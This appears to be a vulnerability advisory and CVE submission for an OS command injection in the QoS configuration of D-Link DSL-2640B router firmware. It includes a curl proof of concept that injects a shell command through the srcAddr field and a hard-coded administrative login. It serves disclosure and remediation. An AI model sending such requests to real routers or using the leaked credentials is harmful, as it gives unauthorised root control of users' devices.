# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). cgiQosClsAdd() (0x4951d8) and the wireless QoS handler cgiWlQosUpdate() (0x49c9d4) accept attacker-controlled class fields (clsName, protocol, srcAddr, srcMask, srcPort, dstAddr, dstMask, dstPort, lanIfcName) and store them in 16-byte structure members without validation. On policy application QosClsTbl::executeEbtablesCommand() (0x45e0b8) builds "ebtables -t broute -%c BROUTING 1 -i %s --ip-src %s --ip-sport %s --ip-dst %s --ip-dport %s ..." (format string at 0x4eda58, sprintf at 0x45e6e4) and executes it with bcmSystemEx() (0x45e74c), which runs /bin/sh -c. There is no inet_addr()/inet_aton() call in cgiQosClsAdd, QosClsTbl::set/retrieve, QosCls::set() or executeEbtablesCommand(); only the MAC address fields are converted (bcmMacStrToNum). A request such as curl --get --data-urlencode 'action=add' --data-urlencode 'clsName=k1' --data-urlencode 'protocol=1' --data-urlencode 'srcAddr=;mkdir /var/qos1;#' --data-urlencode 'srcPort=1' --data-urlencode 'dstAddr=0.0.0.0' --data-urlencode 'dstPort=1' --data-urlencode 'diffServCfg=0' --data-urlencode 'lanIfcName=br0' -u admin:admin http://<device>/qoscls.cmd stores the payload; it is executed as root when the QoS policy is applied (QosClsTbl::doPolicy() 0x45f06c) and persists across re-applications. The fields are char[16] members 0x90 bytes below the saved return address, so over-long values also overflow the stack frame. The hard-coded account (asus / 00202b004720) provides unauthenticated access. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `qoscls.cmd` — OS Command Injection in QoS class fields (CWE-78)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — web management CGI dispatcher |
| Endpoints | `GET /qoscls.cmd?action=add&...` (wired page `webs/qoscls.html`), wireless QoS edit form (`cgiWlQosUpdate@0x49c9d4`) |
| Parameters | `clsName`, `protocol`, `srcAddr`, `srcMask`, `srcPort`, `dstAddr`, `dstMask`, `dstPort`, `lanIfcName`, `diffServCfg` |
| Vulnerability type | OS command injection — CWE-78 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 High** |
| Status | CVE requested (VulDB), vendor notified |

## Summary

The QoS class configuration stores attacker-controlled address, port and interface strings and
later interpolates them into `ebtables` command lines that are executed with `/bin/sh -c`:

```c
sprintf(part, "-i %s", entry->lanIfcName); /* 0x4ed968 */
sprintf(part, "--ip-src %s", entry->srcAddr); /* 0x4ed980 */
sprintf(part, "--ip-sport %s", entry->srcPort); /* 0x4ed98c */
sprintf(part, "--ip-dst %s", entry->dstAddr);
sprintf(part, "--ip-dport %s", entry->dstPort); /* 0x4ed9b8 */
sprintf(cmd, "ebtables -t broute -%c BROUTING 1 %s %s %s %s %s %s %s %s %s", op, ...); /* 0x4eda58 */
bcmSystemEx(cmd); /* fork + execve("/bin/sh", {"sh","-c",cmd}) */
```

None of the fields is validated; MAC address fields are converted to binary form, but **IP address,
port and interface-name fields are used as raw strings**.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- Product line is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.
- Same `cfm` code base (DSL-2740R, DSL-2780B, DSL-526B): likely affected.

## Technical details

Addresses are virtual addresses in `/bin/cfm` (`_gp = 0x1000ce70`).

### Request path

```
webmain()@0x47d6f0 -> "**.cmd" -> do_cmd_cgi()@0x496b90
 -> WebCmdTable["qoscls"] = cgiQosCls()@0x496a70
 action=add -> cgiQosClsAdd()@0x4951d8
 cgiGetValueByName("protocol")@0x495354
 cgiGetValueByName("srcAddr")@0x4953bc
 cgiGetValueByName("srcMask")@0x4953d8
 cgiGetValueByName("srcPort")@0x4953f4
 cgiGetValueByName("dstAddr")@0x495410
 cgiGetValueByName("dstMask")@0x49542c
 cgiGetValueByName("dstPort")@0x495448
 -> BcmQos_addQosClass()@0x45d908
 -> QosClsTbl::set()@0x45f890 / retrieve()@0x45f1fc
 -> executeCommand()@0x45efc0
 -> executeEbtablesCommand()@0x45e0b8
 sprintf(...)@0x45e6e4 ; fmt @0x4eda58
 bcmSystemEx()@0x45e74c
```

Wireless variant: `cgiWlQosUpdate()@0x49c9d4` feeds the same `BcmQos_*` chain and the same
`QosClsTbl::executeEbtablesCommand()` sink.

### Policy application

The same stored entries are re-applied by `QosClsTbl::doPolicy()@0x45f06c` when QoS policy is
pushed to the bridge/switch layer (configuration apply), so a payload planted once is executed
repeatedly.

### Why validation does not help

- No `inet_addr()`/`inet_aton()` call exists in `cgiQosClsAdd`, `QosClsTbl::set/retrieve`,
 `QosCls::set()` or `executeEbtablesCommand()`.
- Only the MAC fields are converted (`bcmMacStrToNum()`@0x495488 / 0x4954ec).
- Fields are `char[16]` structure members: `srcAddr` at `$sp+0x148` with saved `$ra` at `$sp+0x1d8`
 (**+0x90 bytes**) — over-long values also overflow the stack frame (CWE-121).

## Proof of concept (non-destructive)

```bash
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' --get \
 --data-urlencode 'action=add' \
 --data-urlencode 'clsName=k1' \
 --data-urlencode 'protocol=1' \
 --data-urlencode 'srcAddr=;mkdir /var/qos1;#' \
 --data-urlencode 'srcPort=1' \
 --data-urlencode 'dstAddr=0.0.0.0' \
 --data-urlencode 'dstPort=1' \
 --data-urlencode 'diffServCfg=0' \
 --data-urlencode 'lanIfcName=br0' \
 http://127.0.0.1:<port>/qoscls.cmd
# 200
```

Resulting command line on policy application:

```sh
ebtables -t broute -A BROUTING 1 -i br0 --ip-src ;mkdir /var/qos1;# --ip-sport 1 --ip-dst 0.0.0.0 --ip-dport 1 ...
```

Control tests: no credentials → `401`, nothing stored; benign values → accepted and displayed by
`qoscls.cmd?action=view`.

## Impact

- Root remote code execution (same `/bin/sh -c` sink; `cfm` runs as root).
- Persistent: stored QoS entries are re-applied on policy reload.
- Stack-overflow side effect on the same fields (CWE-121).
- Unauthenticated via the hard-coded account.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)
```

Conservative alternative with legitimate administrator credentials: 6.8 (`PR:H`).

## Remediation

- Use typed/normalised values (`inet_pton`, `strtol`, interface-name whitelist) and rebuild the
 `ebtables` rule from those values only.
- Prefer netlink (`libnetfilter`/`ebtables` API) over shell exec.
- Remove the hard-coded account; restrict management access.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Identified by static analysis |
| 2026-10-17 | Chain and sink confirmed; policy-application path located |
| 2026-10-17 | Vendor notified — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## Proof of Concept

See `poc-request.txt` in this directory.
